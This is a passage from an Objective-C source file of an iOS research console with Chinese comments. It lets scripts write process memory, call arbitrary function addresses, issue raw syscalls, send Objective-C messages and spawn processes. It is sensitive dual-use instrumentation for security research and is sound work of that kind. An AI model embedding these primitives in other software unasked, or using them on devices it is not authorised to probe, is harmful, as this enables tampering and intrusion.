                                stringByReplacingOccurrencesOfString:@"\n" withString:@""]
                               stringByReplacingOccurrencesOfString:@"0x" withString:@""];
            if (clean.length < 2 || (clean.length % 2) != 0)
                return @"[memWrite error] hex data 必须是偶数长度（每字节两个 hex 字符）；真二进制用 \"b64:…\" 或 {b64:\"…\"}";
            NSMutableData *md = [NSMutableData dataWithCapacity:clean.length / 2];
            for (NSUInteger i = 0; i + 1 < clean.length; i += 2) {
                unsigned int b = 0;
                if (![[NSScanner scannerWithString:[clean substringWithRange:NSMakeRange(i, 2)]] scanHexInt:&b])
                    return @"[memWrite error] hex data 含非 hex 字符";
                unsigned char c = (unsigned char)b; [md appendBytes:&c length:1];
            }
            bytes = md;
        }
    }
    if (!bytes || bytes.length == 0)
        return @"[memWrite error] data 必须是 hex 串 / \"b64:…\" / {b64:\"…\"}（mach_msg 构造传二进制请用 b64）";
    if (bytes.length > 65536)
        return @"[memWrite error] len must be 1..65536";
    // vm_write 与 vm_read 同族（<mach/vm_map.h>，mach.h 已引入）；就地覆盖写入，无需输出地址参数
    kern_return_t kr = vm_write(mach_task_self(), (vm_address_t)addr,
                                (vm_offset_t)[bytes bytes],
                                (mach_msg_type_number_t)[bytes length]);
    if (kr != KERN_SUCCESS)
        return [NSString stringWithFormat:
            @"[memWrite error] vm_write kr=%d（2=KERN_INVALID_ADDRESS 未映射；4=KERN_PROTECTION_FAILURE 页只读，__TEXT 改不了）", (int)kr];
    return [NSString stringWithFormat:@"{\"ok\":true,\"written\":%lu,\"addr\":\"0x%llx\"}",
            (unsigned long)[bytes length], (unsigned long long)addr];
}

// ============================================================
//  V2.2 objc_msgSend 安全封装（objc_msgSendSafe）：与原 objc_msgSend 区别
//   ① nil recv/sel 返回结构化错误而非静默 0x0
//   ② 参数 >7 直接拒绝（arm64 msgSend 无 stret，多传即崩）
//   ③ 异常转 JSON {ok,value|error}，调用方可清晰区分成功/失败
//   返回整型/指针寄存器(id/BOOL/long)；float/struct 返回方法不适用（同原桥）。
// ============================================================
// ============================================================
//  V2.3 C 函数指针调用（callPtr）：调用 dlopenFW/dlsymAddr 拿到的地址
//   规格：2026-07-22-11-14-51/RYCONSOLE_CALLPTR_SPEC.md（研究侧 2026-09-19 提供）
//   与 objcMsgSendNative 同一套 arity 显式分发 + 位槽打包（arm64 不可变参偷懒）。
//   注意 ① 返回值用 uintptr_t 接，绝不能用 id（ARC 会 retain 标量 → SIGSEGV）
//        ② 字符串参数给 const char*（UTF8String），不是 NSString*
//        ③ 只支持整型/指针返回；float/struct 返回不适用
//   相对规格参考实现的两处修正（构建侧补充）：
//        ④ {buf:<数字>} 的数字就是缓冲大小（规格 3.2 写了 {buf:<n>}，参考实现却只认 v[@"size"]）
//        ⑤ 函数地址先做可读性体检（vm_read 4 字节）→ 垃圾地址给结构化错误，不靠崩溃兜底硬扛
// ============================================================
// ============================================================
//  V2.4.21 变参调用核心（修缺陷报告 ryconsole_2420_callptr_variadic_defect_report.md §1-§3）
//   根因：旧 callPtr 的 arity 分发用【固定原型】(uintptr_t(*)(void*,...))fp——实参全塞
//        寄存器 x0-x7；而 arm64 ABI 规定变参函数的【未命名实参必须上栈】，libc 的
//        syscall() 用 va_arg 从栈读 → 读到寄存器垃圾 → ≥1 实参静默返回假 EINVAL/ENOENT
//        （不崩溃不报错，极具迷惑性；0 实参因 x0 恰好是命名参数而侥幸正确）。
//   修法：经【真正的变参函数指针类型】(uintptr_t(*)(uintptr_t,...)) 调用，
//        clang 自动按 ABI 把未命名实参上栈。无需 libffi / 手写汇编。
//   约定：第 0 个实参 = 命名参数（syscall 的 number / printf 的 fmt），其余全按未命名。
//   红线不变：只支持整型/指针返回；float/struct 返回不适用。
// ============================================================
static uintptr_t ryVariadicCall(uintptr_t fp, void **slots, int n) {
    switch (n) {
        case 1:  return ((uintptr_t(*)(uintptr_t, ...))fp)((uintptr_t)slots[0]);
        case 2:  return ((uintptr_t(*)(uintptr_t, ...))fp)((uintptr_t)slots[0], (uintptr_t)slots[1]);
        case 3:  return ((uintptr_t(*)(uintptr_t, ...))fp)((uintptr_t)slots[0], (uintptr_t)slots[1], (uintptr_t)slots[2]);
        case 4:  return ((uintptr_t(*)(uintptr_t, ...))fp)((uintptr_t)slots[0], (uintptr_t)slots[1], (uintptr_t)slots[2], (uintptr_t)slots[3]);
        case 5:  return ((uintptr_t(*)(uintptr_t, ...))fp)((uintptr_t)slots[0], (uintptr_t)slots[1], (uintptr_t)slots[2], (uintptr_t)slots[3], (uintptr_t)slots[4]);
        case 6:  return ((uintptr_t(*)(uintptr_t, ...))fp)((uintptr_t)slots[0], (uintptr_t)slots[1], (uintptr_t)slots[2], (uintptr_t)slots[3], (uintptr_t)slots[4], (uintptr_t)slots[5]);
        case 7:  return ((uintptr_t(*)(uintptr_t, ...))fp)((uintptr_t)slots[0], (uintptr_t)slots[1], (uintptr_t)slots[2], (uintptr_t)slots[3], (uintptr_t)slots[4], (uintptr_t)slots[5], (uintptr_t)slots[6]);
        default: return ((uintptr_t(*)(uintptr_t, ...))fp)((uintptr_t)slots[0], (uintptr_t)slots[1], (uintptr_t)slots[2], (uintptr_t)slots[3], (uintptr_t)slots[4], (uintptr_t)slots[5], (uintptr_t)slots[6], (uintptr_t)slots[7]);
    }
}

static NSString *callPtrCommon(NSString *addrHex, NSArray *args, NSDictionary *opts, BOOL variadic) {
    if (![addrHex isKindOfClass:[NSString class]] || !addrHex.length)
        return @"{\"ok\":false,\"error\":\"[callPtr error] addrHex must be a non-empty hex string 形如 \\\"0x00000002218bbdc4\\\"  |  签名: callPtr(addrHex, args, opts)  |  查参数: primHelp(\\\"callPtr\\\")\"}";
    uintptr_t fp = objcHexToPtr(addrHex);
    if (!fp) return @"{\"ok\":false,\"error\":\"[callPtr error] null address (addrHex 形如 0x...)  |  签名: callPtr(addrHex, args, opts)\"}";

    // 函数地址体检：不可读 → 干净报错（调用垃圾地址 = SIGSEGV，@try 拦不住）
    {
        vm_offset_t probe = 0; mach_msg_type_number_t pc = 0;
        kern_return_t kr = vm_read(mach_task_self(), (mach_vm_address_t)fp, 4, &probe, &pc);
        if (kr != KERN_SUCCESS) {
            if (probe) vm_deallocate(mach_task_self(), probe, (vm_size_t)pc);
            return [NSString stringWithFormat:
                    @"{\"ok\":false,\"error\":\"[callPtr error] 地址 0x%llx 不可读 (vm_read kr=0x%x) —— 不是有效的函数指针\""
                     @",\"hint\":\"地址来自 dlsymAddr/symResolve 的 0x… 串；先 memRead(addr,8) 确认可读\"}",
                    (unsigned long long)fp, (unsigned int)kr];
        }
        if (probe) vm_deallocate(mach_task_self(), probe, (vm_size_t)pc);
    }

    NSUInteger defaultBuf = 1024;
    if ([opts isKindOfClass:[NSDictionary class]] && opts[@"bufSize"]) {
        NSUInteger b = (NSUInteger)[opts[@"bufSize"] unsignedLongLongValue];
        if (b > 0 && b <= 65536) defaultBuf = b;
    }

    unsigned long long nums[16] = {0};
    void *slots[16] = {0};
    NSMutableArray *inbufs = [NSMutableArray array];      // {buf:...} 分配的缓冲（按出现顺序）
    NSMutableArray *bufIdx = [NSMutableArray array];      // [槽位, 大小] 成对；输出 key 取 i/2 顺序号 → buf0/buf1
    int n = 0;
    for (id v in (args ?: @[])) {
        if (n >= 16) return @"{\"ok\":false,\"error\":\"[callPtr error] too many args (>16)\"}";
        if (v == nil || [v isKindOfClass:[NSNull class]]) { slots[n] = NULL; }
        else if ([v isKindOfClass:[NSNumber class]]) {
            nums[n] = [v unsignedLongLongValue];
            slots[n] = (void *)nums[n];
        }
        else if ([v isKindOfClass:[NSString class]]) {
            slots[n] = (void *)[v UTF8String];            // ★ C 字符串（不是 NSString 对象）
        }
        else if ([v isKindOfClass:[NSDictionary class]] && v[@"hex"]) {
            slots[n] = (void *)objcHexToPtr(v[@"hex"]);
        }
        else if ([v isKindOfClass:[NSDictionary class]] && (v[@"buf"] || v[@"str"])) {
            // 大小优先级：{buf:<数字>} > {size:<n>} > opts.bufSize > 1024（上限 65536）
            NSUInteger sz = defaultBuf;
            if ([v[@"buf"] isKindOfClass:[NSNumber class]] && [v[@"buf"] unsignedLongLongValue] > 0)
                sz = (NSUInteger)[v[@"buf"] unsignedLongLongValue];
            else if ([v[@"size"] isKindOfClass:[NSNumber class]] && [v[@"size"] unsignedLongLongValue] > 0)
                sz = (NSUInteger)[v[@"size"] unsignedLongLongValue];
            if (sz == 0 || sz > 65536) sz = defaultBuf;
            void *p = calloc(1, sz);
            if (!p) return @"{\"ok\":false,\"error\":\"[callPtr error] buf alloc failed\"}";
            if (v[@"str"]) { const char *s = [[NSString stringWithFormat:@"%@", v[@"str"]] UTF8String]; strncpy(p, s ?: "", sz - 1); }
            slots[n] = p;
            [inbufs addObject:[NSValue valueWithPointer:p]];
            [bufIdx addObject:@(n)];
            [bufIdx addObject:@(sz)];
        }
        else { slots[n] = NULL; }
        n++;
    }

    if (variadic && n < 1)
        return @"{\"ok\":false,\"error\":\"[callVariadic error] 变参调用至少 1 个实参（第 0 个=命名参数，如 syscall 的 number）\""
                @",\"签名\":\"callVariadic(addrHex, args, opts) — 与 callPtr 同一套打包，但实参按 arm64 变参 ABI 上栈\"}";

    uintptr_t r = 0;
    @try {
        if (variadic) {
            r = ryVariadicCall(fp, slots, n);
        } else switch (n) {
            case 0: r = ((uintptr_t(*)(void))fp)(); break;
            case 1: r = ((uintptr_t(*)(void *))fp)(slots[0]); break;
            case 2: r = ((uintptr_t(*)(void *, void *))fp)(slots[0], slots[1]); break;
            case 3: r = ((uintptr_t(*)(void *, void *, void *))fp)(slots[0], slots[1], slots[2]); break;
            case 4: r = ((uintptr_t(*)(void *, void *, void *, void *))fp)(slots[0], slots[1], slots[2], slots[3]); break;
            case 5: r = ((uintptr_t(*)(void *, void *, void *, void *, void *))fp)(slots[0], slots[1], slots[2], slots[3], slots[4]); break;
            case 6: r = ((uintptr_t(*)(void *, void *, void *, void *, void *, void *))fp)(slots[0], slots[1], slots[2], slots[3], slots[4], slots[5]); break;
            case 7: r = ((uintptr_t(*)(void *, void *, void *, void *, void *, void *, void *))fp)(slots[0], slots[1], slots[2], slots[3], slots[4], slots[5], slots[6]); break;
            case 8: r = ((uintptr_t(*)(void *, void *, void *, void *, void *, void *, void *, void *))fp)(slots[0], slots[1], slots[2], slots[3], slots[4], slots[5], slots[6], slots[7]); break;
            case 9: r = ((uintptr_t(*)(void *, void *, void *, void *, void *, void *, void *, void *, void *))fp)(slots[0], slots[1], slots[2], slots[3], slots[4], slots[5], slots[6], slots[7], slots[8]); break;
            case 10: r = ((uintptr_t(*)(void *, void *, void *, void *, void *, void *, void *, void *, void *, void *))fp)(slots[0], slots[1], slots[2], slots[3], slots[4], slots[5], slots[6], slots[7], slots[8], slots[9]); break;
            case 11: r = ((uintptr_t(*)(void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *))fp)(slots[0], slots[1], slots[2], slots[3], slots[4], slots[5], slots[6], slots[7], slots[8], slots[9], slots[10]); break;
            case 12: r = ((uintptr_t(*)(void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *))fp)(slots[0], slots[1], slots[2], slots[3], slots[4], slots[5], slots[6], slots[7], slots[8], slots[9], slots[10], slots[11]); break;
            case 13: r = ((uintptr_t(*)(void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *))fp)(slots[0], slots[1], slots[2], slots[3], slots[4], slots[5], slots[6], slots[7], slots[8], slots[9], slots[10], slots[11], slots[12]); break;
            case 14: r = ((uintptr_t(*)(void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *))fp)(slots[0], slots[1], slots[2], slots[3], slots[4], slots[5], slots[6], slots[7], slots[8], slots[9], slots[10], slots[11], slots[12], slots[13]); break;
            case 15: r = ((uintptr_t(*)(void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *))fp)(slots[0], slots[1], slots[2], slots[3], slots[4], slots[5], slots[6], slots[7], slots[8], slots[9], slots[10], slots[11], slots[12], slots[13], slots[14]); break;
            case 16: r = ((uintptr_t(*)(void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *))fp)(slots[0], slots[1], slots[2], slots[3], slots[4], slots[5], slots[6], slots[7], slots[8], slots[9], slots[10], slots[11], slots[12], slots[13], slots[14], slots[15]); break;
            default: r = ((uintptr_t(*)(void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *, void *))fp)(slots[0], slots[1], slots[2], slots[3], slots[4], slots[5], slots[6], slots[7], slots[8], slots[9], slots[10], slots[11], slots[12], slots[13], slots[14], slots[15]); break;
        }
    } @catch (NSException *e) {
        for (NSValue *bv in inbufs) free([bv pointerValue]);
        NSString *reason = [e.reason stringByReplacingOccurrencesOfString:@"\"" withString:@"'"];
        return [NSString stringWithFormat:@"{\"ok\":false,\"error\":\"[callPtr exception] %@\"}", reason];
    }

    // ★ V2.4.23：errno 紧跟调用捕获（同线程语义；后面任何 libc 调用都可能污染它）。
    //   固定元数（callPtr）与变参（callVariadic/syscallN）路径失败统一附 errno，满足
    //   bugreport_callptr_multarg_2423 验收（kill 坏 pid 须回 errno=3 ESRCH）。
    int callErrno = 0;
    if (r == (uintptr_t)-1) callErrno = errno;

    // 回传 {buf:} 缓冲内容（base64）。key 用「出现顺序」序号 buf0/buf1…，与参数槽位无关，
    // 方便后续脚本按固定 key 解析（第 k 个缓冲恒为 out.bufK）。
    // ★ V2.4.21 同时回传 bufAddrK（缓冲的地址）—— sysctl 的 oldlenp 这类
    //   "内核往里写、JS 还得知道它在哪"的场景必需（可加法回传，不破坏旧探针）。
    NSMutableString *outs = [NSMutableString string];
    for (NSUInteger i = 0; i + 1 < bufIdx.count; i += 2) {
        NSUInteger slot = (NSUInteger)[bufIdx[i] unsignedIntegerValue];   // 槽位（仅用于取回指针）
        NSUInteger sz = (NSUInteger)[bufIdx[i + 1] unsignedIntegerValue];
        void *p = slots[slot];
        NSData *d = [NSData dataWithBytes:p length:sz];
        [outs appendFormat:@"%@\"buf%lu\":\"%@\"", (outs.length ? @"," : @""), (unsigned long)(i / 2),
                           [d base64EncodedStringWithOptions:0]];
        [outs appendFormat:@",\"bufAddr%lu\":\"0x%llx\"", (unsigned long)(i / 2),
                           (unsigned long long)(uintptr_t)p];
    }
    for (NSValue *bv in inbufs) free([bv pointerValue]);

    // ★ V2.6.6 修复（帖子 #29 真因）：callPtr 返回值纳入 V2.4.33 的对象存活表。
    //   机制源自 V2.4.33（objcMsgSendNative/xpcSend 早已有此保活），本次 V2.6.6 才给 callPtr 补上——
    //   此前 callPtr 返回的 CFString 等 autoreleased 对象在 JSC drain 后即悬垂，
    //   下一次 {hex:...} 传参命中野指针 → CFDictionarySetValue 内部 hash/retain 卡死（非崩溃故 crashGuard 不触发）。
    //   objcLiveHandleRetain 内置三道门禁（高位非零/未 8 对齐/vm_read 不可读）会自动跳过标量返回值，
    //   只保活真堆对象，因此 strlen=5 / kr=0 / fd=3 这类标量不受影响。
    // ★ V2.6.7 回归修复（帖子 #29 回帖 #50）：void 返回函数的 x0 是未定义残留值，
    //   对它做 strip+retain 会把垃圾当对象 → CFDictionarySetValue/RemoveAllValues 等
    //   void API 稳定挂起（非崩溃，crashGuard 不触发）。JS 侧拿不到函数签名元数据，
    //   由调用方显式标注：opts {void:true} 或 {keep:false} 跳过返回值保活。
    //   默认仍保活（V2.6.6 的 #29 修复保持），需对象返回的老脚本不用改。
    BOOL skipRetain = NO;
    if ([opts isKindOfClass:[NSDictionary class]]) {
        skipRetain = [opts[@"void"] boolValue] || (opts[@"keep"] && ![opts[@"keep"] boolValue]);
    }
    if (!skipRetain) objcLiveHandleRetainMaybeSigned(r);   // V2.6.6：先剥 PAC 签名再保活（-1 哨兵内部跳过）

    // V2.4.29：统一补 ret 别名（十进制整数，便于 JS 侧 krWhy(res.ret) / 数值比较，避免只靠 "value" hex 串误读）。
    // 失败时 r==-1 的有符号即为 -1，与 errno 语义一致；正常返回值/指针地址按有符号回显（用户态地址高位为 0，不会变负）。
    long long sr = (long long)r;
    NSString *retField = [NSString stringWithFormat:@",\"ret\":%lld", sr];
    NSString *variadicExtra = @"";
    if (variadic) variadicExtra = @",\"variadic\":true";
    if (r == (uintptr_t)-1) {
        variadicExtra = [variadicExtra stringByAppendingFormat:@",\"errno\":%d", callErrno];
    }
    if (outs.length) {
        return [NSString stringWithFormat:@"{\"ok\":true%@%@,\"value\":\"0x%llx\",\"out\":{%@}}",
                retField, variadicExtra, (unsigned long long)r, outs];
    }
    return [NSString stringWithFormat:@"{\"ok\":true%@%@,\"value\":\"0x%llx\"}",
            retField, variadicExtra, (unsigned long long)r];
}

// ★ V2.4.23 回归修复：callPtr 恢复到固定元数寄存器传参路径（variadic=NO）。
//   2.4.22 把 callPtr 并入 ryVariadicCall 变参通道后，固定元数 libc 符号
//   （memset/kill/mmap/proc_pidinfo/getattrlist 等）的 x1–x7 实参在真机错位为垃圾，
//   多参调用整条失效（证据见 bugreport_callptr_multarg_2423.md：kill(14056,0) 与
//   kill(999999,0) 返回逐字节相同 → x1 未送达）。
//   结论：arm64 下固定元数目标应按 AAPCS 从 x0–x7 取参，不应走 va_list 上栈路径。
//   现分工：callPtr ≡ 固定元数入口（覆盖 95% 用例，含 syscall：其 number 在 x0、其余在
//   x1–x7，同样只需正确填 x0–x7）；真正需 va_list 的变参目标（printf 等）走 callVariadic，
//   受控 syscall 走 syscallN。失败统一附 errno。
static NSString *callPtrNative(NSString *addrHex, NSArray *args, NSDictionary *opts) {
    return callPtrCommon(addrHex, args, opts, NO);
}

// ★ V2.4.21 callVariadic：变参函数调用入口（syscall/printf 族）。
//   第 0 个实参=命名参数，其余按未命名上栈；成功回传含 "variadic":true，
//   返回 -1 时附 errno（当场分清 EINVAL/EPERM/ENOENT，不再有"假错误码"）。
static NSString *callVariadicNative(NSString *addrHex, NSArray *args, NSDictionary *opts) {
    return callPtrCommon(addrHex, args, opts, YES);
}

// ============================================================
//  V2.4.21 syscallN：变参 syscall 的受控入口（缺陷报告 §3.2 + §4 黑名单加固）
//   syscallN(number, args[], opts) ≡ syscall(number, ...args)，但：
//   ① 号段校验：0 <= number < nsysent（注册时 sysctl kern.nsysent，读不到退 512）。
//      27B2 实测越界号内核直接 SIGSYS 杀进程（不返 ENOSYS）→ 现在受控报错不自杀；
//   ② 死亡名单 {45:csops}：2.4.20 实测经变参路径调用即死 → 默认拦截，
//      opts {allowDead:true} 显式放行（研究者自己担责）；
//   ③ 走 ryVariadicCall 同一条变参通道 → 实参真正上栈，终结"假 EINVAL"。
//   实参支持：数字 / "0x.." 十六进制串 / {hex:"0x.."}；字符串与 {buf:} 缓冲请用 callVariadic。
// ============================================================
static int ryNsysent = 0;   // 惰性初始化，进程内只读一次
static NSString *syscallNNative(JSValue *numVal, NSArray *args, NSDictionary *opts) {
    if (!numVal || numVal.isUndefined || numVal.isNull || !numVal.isNumber)
        return @"{\"ok\":false,\"error\":\"[syscallN error] 第一参数必须是 syscall 号（整数）\""
                @",\"签名\":\"syscallN(number, args, opts) 例: syscallN(202, [mibHex, 2, bufHex, lenPtrHex, 0, 0])\"}";
    if (!ryNsysent) {
        size_t sz = sizeof(ryNsysent);
        if (sysctlbyname("kern.nsysent", &ryNsysent, &sz, NULL, 0) != 0 || ryNsysent <= 0)
            ryNsysent = 512;    // 读不到就取保守值：宁可受控报错，不可 SIGSYS 自杀
    }
    long number = [numVal toNumber].longValue;
    if (number < 0 || number >= ryNsysent)
        return [NSString stringWithFormat:
                @"{\"ok\":false,\"error\":\"[syscallN error] syscall 号 %ld 越界（nsysent=%d）\""
                @",\"hint\":\"27B2 越界号 = 内核 SIGSYS 杀进程且 JS 捕获不到 —— 已受控拦截\",\"nsysent\":%d}",
                number, ryNsysent, ryNsysent];
    if (number == 45 && ![opts[@"allowDead"] boolValue])
        return @"{\"ok\":false,\"error\":\"[syscallN error] syscall 45 (csops) 在实验死亡名单（2.4.20 实测调用即杀进程）\""
                @",\"hint\":\"确要试验：opts 传 {allowDead:true}；或用 callPtr 直调 csops 符号（非变参路径，风险未排除）\"}";

    void *sc = dlsym(RTLD_DEFAULT, "syscall");
    if (!sc) return @"{\"ok\":false,\"error\":\"[syscallN error] dlsym(RTLD_DEFAULT, \\\"syscall\\\") 失败\"}";

    unsigned long long nums[8] = {0};
    void *slots[8] = {0};
    int n = 0;
    nums[0] = (unsigned long long)number; slots[0] = (void *)nums[0]; n = 1;
    for (id v in (args ?: @[])) {
        if (n >= 8) return @"{\"ok\":false,\"error\":\"[syscallN error] too many args (>7 实参)\"}";
        if (v == nil || [v isKindOfClass:[NSNull class]]) { slots[n] = NULL; }
        else if ([v isKindOfClass:[NSNumber class]]) {
            nums[n] = [v unsignedLongLongValue]; slots[n] = (void *)nums[n];
        }
        else if ([v isKindOfClass:[NSString class]] && [(NSString *)v hasPrefix:@"0x"]) {
            slots[n] = (void *)objcHexToPtr(v);
        }
        else if ([v isKindOfClass:[NSDictionary class]] && v[@"hex"]) {
            slots[n] = (void *)objcHexToPtr(v[@"hex"]);
        }
        else return @"{\"ok\":false,\"error\":\"[syscallN error] 实参只支持 数字 / \\\"0x..\\\" / {hex:..}\""
                     @",\"hint\":\"字符串/缓冲槽请用 callVariadic（同一变参通道 + callPtr 打包全家桶）\"}";
        n++;
    }

    uintptr_t r = ryVariadicCall((uintptr_t)sc, slots, n);
    if (r == (uintptr_t)-1) {
        int e = errno;
        return [NSString stringWithFormat:@"{\"ok\":true,\"value\":\"0x%llx\",\"ret\":-1,\"errno\":%d,\"syscallNo\":%ld}",
                (unsigned long long)r, e, number];
    }
    return [NSString stringWithFormat:@"{\"ok\":true,\"value\":\"0x%llx\",\"variadic\":true,\"syscallNo\":%ld}",
            (unsigned long long)r, number];
}

static NSString *objcMsgSendSafeNative(id recvArg, NSString *selName, NSArray *args) {
    uintptr_t rp = objcHexToPtr(recvArg);
    if (!rp) return @"{\"ok\":false,\"error\":\"null receiver\"}";
    // ★ 接收方体检（V2.2.7）：垃圾指针发消息必 SIGSEGV（@try 拦不住信号级崩溃）。
    //   先用 vm_read 探一下接收方前 16 字节可不可读 —— 不可读就直接给结构化错误，
    //   而不是让 objc_msgSend 去解引用 isa 当场崩掉。（安全测试 Agent 实测踩过：给 x0 垃圾对象发消息）
    //   只探"长得像堆指针"的：奇数地址 / 高位非 0 可能是 tagged pointer（不是真实内存），别误杀。
    if (((rp & 0x1ULL) == 0) && ((rp >> 47) == 0) && (rp > 0x1000ULL)) {
        vm_offset_t probe = 0; mach_msg_type_number_t pc = 0;
        kern_return_t kr = vm_read(mach_task_self(), (mach_vm_address_t)rp, 16, &probe, &pc);
        if (kr != KERN_SUCCESS) {
            if (probe) vm_deallocate(mach_task_self(), probe, (vm_size_t)pc);
            return [NSString stringWithFormat:
                    @"{\"ok\":false,\"error\":\"receiver 0x%llx 不可读 (vm_read kr=0x%x) —— 垃圾/野指针，消息未发送\""
                     @",\"hint\":\"先用 memRead 验证这块内存可读且确是对象（objcDesc 体检更好），再发消息\"}",
                    (unsigned long long)rp, (unsigned int)kr];
        }
        if (probe) vm_deallocate(mach_task_self(), probe, (vm_size_t)pc);
    }
    id recv = (__bridge id)(void *)rp;
    if (![selName isKindOfClass:[NSString class]] || !selName.length)
        return @"{\"ok\":false,\"error\":\"bad selector\"}";
    SEL sel = [selName hasPrefix:@"0x"] ? (SEL)objcHexToPtr(selName) : sel_registerName([selName UTF8String]);
    if (!sel) return @"{\"ok\":false,\"error\":\"null selector\"}";

    id objs[8] = {nil};
    unsigned long long nums[8] = {0};
    void *slots[8] = {0};
    int n = 0;
    for (id v in (args ?: @[])) {
        if (n >= 8) return @"{\"ok\":false,\"error\":\"too many args (>7)\"}";
        if (v == nil || [v isKindOfClass:[NSNull class]]) { slots[n] = NULL; }
        else if ([v isKindOfClass:[NSNumber class]]) {
            if (strcmp([v objCType], "c") == 0 || strcmp([v objCType], "B") == 0)
                nums[n] = (unsigned long long)([v boolValue] ? 1 : 0);
            else nums[n] = [v unsignedLongLongValue];
            slots[n] = (void *)nums[n];
        }
        else if ([v isKindOfClass:[NSDictionary class]] && v[@"hex"]) { slots[n] = (void *)objcHexToPtr(v[@"hex"]); }
        else if ([v isKindOfClass:[NSString class]]) { objs[n] = v; slots[n] = (__bridge void *)objs[n]; }
        else { slots[n] = NULL; }
        n++;
    }
    @try {
        // ★ 同 objcMsgSendNative：必须是 __unsafe_unretained，
        //   否则标量返回值（count/length/BOOL…）会被 ARC objc_retain 成野指针 → SIGSEGV。
        __unsafe_unretained id ret = nil;
        switch (n) {
            case 0: ret = ((id(*)(id, SEL))objc_msgSend)(recv, sel); break;
            case 1: ret = ((id(*)(id, SEL, void *))objc_msgSend)(recv, sel, slots[0]); break;
            case 2: ret = ((id(*)(id, SEL, void *, void *))objc_msgSend)(recv, sel, slots[0], slots[1]); break;
            case 3: ret = ((id(*)(id, SEL, void *, void *, void *))objc_msgSend)(recv, sel, slots[0], slots[1], slots[2]); break;
            case 4: ret = ((id(*)(id, SEL, void *, void *, void *, void *))objc_msgSend)(recv, sel, slots[0], slots[1], slots[2], slots[3]); break;
            case 5: ret = ((id(*)(id, SEL, void *, void *, void *, void *, void *))objc_msgSend)(recv, sel, slots[0], slots[1], slots[2], slots[3], slots[4]); break;
            case 6: ret = ((id(*)(id, SEL, void *, void *, void *, void *, void *, void *))objc_msgSend)(recv, sel, slots[0], slots[1], slots[2], slots[3], slots[4], slots[5]); break;
            default: ret = ((id(*)(id, SEL, void *, void *, void *, void *, void *, void *, void *))objc_msgSend)(recv, sel, slots[0], slots[1], slots[2], slots[3], slots[4], slots[5], slots[6]); break;
        }
        objcLiveHandleRetain((uintptr_t)ret);   // V2.4.33：同 objcMsgSendNative，保活返回的堆对象
        return [NSString stringWithFormat:@"{\"ok\":true,\"value\":\"%@\"}", objcHexFromPtr((uintptr_t)ret)];
    } @catch (NSException *e) {
        return [NSString stringWithFormat:@"{\"ok\":false,\"error\":\"%@\"}", e.reason];
    }
}

static NSDictionary *posixSpawnNative(NSString *path, NSArray *argvArr, double timeoutSec) {
    if (timeoutSec <= 0 || timeoutSec > 30) timeoutSec = 5;
    int cap = (int)(argvArr.count ?: 0) + 2;
    char **argv = (char **)calloc((size_t)cap, sizeof(char *));
    if (!argv) return @{@"err": @"oom"};
    argv[0] = strdup([path UTF8String]);
    int i = 1;
    for (id v in argvArr) { if ([v isKindOfClass:[NSString class]] && i < cap - 1) argv[i++] = strdup([v UTF8String]); }
    argv[i] = NULL;
    extern char **environ;
    pid_t pid = -1;
    int sp = posix_spawn(&pid, [path UTF8String], NULL, NULL, argv, environ);
    for (int j = 0; j < cap && argv[j]; j++) free(argv[j]);
    free(argv);
    if (sp != 0) return @{@"spawn": @((long)sp), @"errstr": [NSString stringWithUTF8String:strerror(sp)]};
    int status = 0; BOOL done = NO;
    double deadline = CFAbsoluteTimeGetCurrent() + timeoutSec;
    while (CFAbsoluteTimeGetCurrent() < deadline) {
        pid_t r = waitpid(pid, &status, WNOHANG);
        if (r == pid || r < 0) { done = YES; break; }
        usleep(50000);
    }
    NSMutableDictionary *res = [NSMutableDictionary dictionaryWithObject:@(pid) forKey:@"pid"];
    if (!done) { res[@"timeout"] = @YES; return res; }
    if (WIFEXITED(status)) res[@"exit"] = @(WEXITSTATUS(status));
    if (WIFSIGNALED(status)) res[@"signal"] = @(WTERMSIG(status));
    return res;
}

// ---- 内嵌脚本库：把整套 JS 探针环境打进 IPA，离线可用 ----
static NSArray<NSString*> *bundledScripts(void) {
    NSString *res = [[NSBundle mainBundle] resourcePath];
    NSMutableArray *out = [NSMutableArray array];
    NSDirectoryEnumerator *e = [[NSFileManager defaultManager] enumeratorAtPath:res];
    NSString *f;
    while ((f = [e nextObject])) {
        if ([[f pathExtension] isEqualToString:@"js"])
            [out addObject:[f lastPathComponent]];
    }
    [out sortUsingSelector:@selector(compare:)];
    return out;
}
static NSString *loadBundledScript(NSString *name) {
    NSString *res = [[NSBundle mainBundle] resourcePath];
    NSString *full = [res stringByAppendingPathComponent:name];
    if (![[NSFileManager defaultManager] fileExistsAtPath:full]) {
        NSDirectoryEnumerator *e = [[NSFileManager defaultManager] enumeratorAtPath:res];
        NSString *f;
        while ((f = [e nextObject])) {
            if ([[f lastPathComponent] isEqualToString:name]) {
                full = [res stringByAppendingPathComponent:f];
                break;
            }
        }
    }
    NSError *err;
    NSString *src = [NSString stringWithContentsOfFile:full encoding:NSUTF8StringEncoding error:&err];
    return src ?: [NSString stringWithFormat:@"[loadBundledScript] read error: %@", err.localizedDescription];
}

// ---- 用户脚本库：Documents 目录（可写、持久），用于运行时粘贴保存新脚本 ----
static NSString *docsDir(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    return docs.firstObject ?: NSTemporaryDirectory();
}
// 返回 @[@{@"name":, @"source":@"bundle"|@"docs"}, ...]，bundle 优先、docs 可覆盖同名
static NSArray<NSDictionary*> *allScripts(void) {
    NSMutableArray *out = [NSMutableArray array];
    NSMutableSet *seen = [NSMutableSet set];
    NSString *dd = docsDir();
    NSArray *df = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:dd error:nil];
    for (NSString *f in df) {
        if ([[f pathExtension] isEqualToString:@"js"]) {
            [out addObject:@{@"name":f, @"source":@"docs"}];
            [seen addObject:f];
        }
    }
    for (NSString *n in bundledScripts()) {
        if (![seen containsObject:n]) {
            [out addObject:@{@"name":n, @"source":@"bundle"}];
            [seen addObject:n];
        }
    }
    [out sortUsingComparator:^NSComparisonResult(NSDictionary *a, NSDictionary *b){
        return [a[@"name"] compare:b[@"name"]];
    }];
